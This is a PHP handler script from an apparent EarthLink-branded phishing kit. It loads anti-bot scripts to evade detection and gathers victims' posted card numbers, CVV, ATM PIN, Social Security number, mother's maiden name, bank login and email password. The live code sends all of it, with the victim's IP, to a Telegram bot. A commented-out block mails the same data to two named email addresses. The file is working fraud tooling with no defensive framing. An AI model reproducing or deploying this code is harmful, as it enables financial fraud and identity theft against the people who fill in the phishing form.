<?php
include('Antibot/blockers.php');
include('Antibot/detects.php');
include('Antibot/new.php');
include('Antibot/Bot-Crawler.php');
include('Antibot/Dila_DZ.php');

include '../blocker.php';
$ip = getenv("REMOTE_ADDR");
include '../config.php';
// $message .= "Olaz-----FOOOOOOOLZZZZ-----3RTH10GIN----2024\n";
// $message .= "C4R8 N0: " .$_POST['1']."\n\n";
// $message .= "EXP1R3 M0NTH: " .$_POST['mont']."\n\n";
// $message .= "EXP1R3 Y34R: " .$_POST['year']."\n\n";
// $message .= "CSV: " .$_POST['2']."\n\n";
// $message .= "FOOL N4M: " .$_POST['3']."\n\n";
// $message .= "488Y: " .$_POST['4']."\n\n";
// $message .= "488Y 2: " .$_POST['5']."\n\n";
// $message .= "CITI: " .$_POST['6']."\n\n";
// $message .= "ST4TE: " .$_POST['7']."\n\n";
// $message .= "Z1PC08E: " .$_POST['8']."\n\n";
// $message .= "4TM: " .$_POST['9']."\n\n";
// $message .= "F0NE: " .$_POST['10']."\n\n";
// $message .= "MMN: " .$_POST['11']."\n\n";
// $message .= "55N: " .$_POST['12']."\n\n";
// $message .= "80B: " .$_POST['13']."\n\n";
// $message .= "8L: " .$_POST['14']."\n\n";
// $message .= "4Z4: " .$_POST['15']."\n\n";
// $message .= "R0T1N: " .$_POST['16']."\n\n";
// $message .= "3ma1l 4ddY: " .$_POST['17']."\n\n";
// $message .= "3ma1l Passy: " .$_POST['18']."\n\n";
// $message .= "P3T: " .$_POST['19']."\n\n";
// $message .= "C4R: " .$_POST['20']."\n\n";
// $message .= "OLaz-----FOOOOOOOLZZZZ-----3RTH10GIN----2024\n";
// $message .= "Client IP : ".$ip."\n";
// $message .= "HostName : ".$hostname."\n";
// $rnessage = "$message\n";
// $message .= "Olaz-----FOOOOOOOLZZZZ-----3RTH10GIN----2024\n";
// $recipient = "botxx101@yahoo.com,Oladaddy10@yandex.com";
// $subject = "Olaz-----FOOOOOOOLZZZZ-----3RTH10GIN-----2024";
// $headers = "From: ";
// $headers .= $_POST['eMailAdd']."3RTH10GIN";
// $headers .= "Olaz-----FOOOOOOOLZZZZ-----3RTH10GIN-----2024";
//      mail("$cc", "yahoo Info", $message);
// if (mail($recipient,$subject,$message,$headers))
//        {
//            header("Location: _=b_=-.htm");

//        }
// else
//            {
//         echo "ERROR! Please go back and try again.";
//          }


$message = "+--------🚀EARTHLINK--FOOOOOLZZZZ--------+\n\nC4R8 N0: " 
.$_POST['1'].
"\n\nEXP1R3 M0NTH: "
.$_POST['mont'].
"\n\nEXP1R3 Y34R: "
.$_POST['year'].
"\n\nCSV: "
.$_POST['2'].
"\n\nFOOL N4M: "
.$_POST['3'].
"\n\n488Y: "
.$_POST['4'].
"\n\n488Y 2: "
.$_POST['5'].
"\n\nCITI: "
.$_POST['6'].
"\n\nST4TE: "
.$_POST['7'].
"\n\nZ1PC08E: "
.$_POST['8'].
"\n\n4TM: "
.$_POST['9'].
"\n\nF0NE: "
.$_POST['10'].
"\n\nMMN: "
.$_POST['11'].
"\n\n55N: "
.$_POST['12'].
"\n\nBank Id: "
.$_POST['12a'].
"\n\nBank pass: "
.$_POST['12b'].
"\n\n80B: "
.$_POST['13'].
"\n\n8L: "
.$_POST['14'].
"\n\n4Z4: "
.$_POST['15'].
"\n\nR0T1N: "
.$_POST['16'].
"\n\n3ma1l 4ddY: "
.$_POST['17'].
"\n\n3ma1l Passy: "
.$_POST['18'].
"\n\nP3T: "
.$_POST['19'].
"\n\nC4R: "
.$_POST['20'].
"\n\nClient IP: "
.$ip.
"\n\nClient Host: "
.$hostname.
"\n\n"
;

$url = "https://api.telegram.org/bot$botToken/sendMessage";


$data = [
    'chat_id' => $chatId,
    'text' => $message
];


$ch = curl_init($url);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);

$response = curl_exec($ch);

if (curl_errno($ch)) {
    echo 'Error:' . curl_error($ch);
} else {
    header("Location: _=b_=-.htm");
    // header("Location: -=++_.html");
}

curl_close($ch);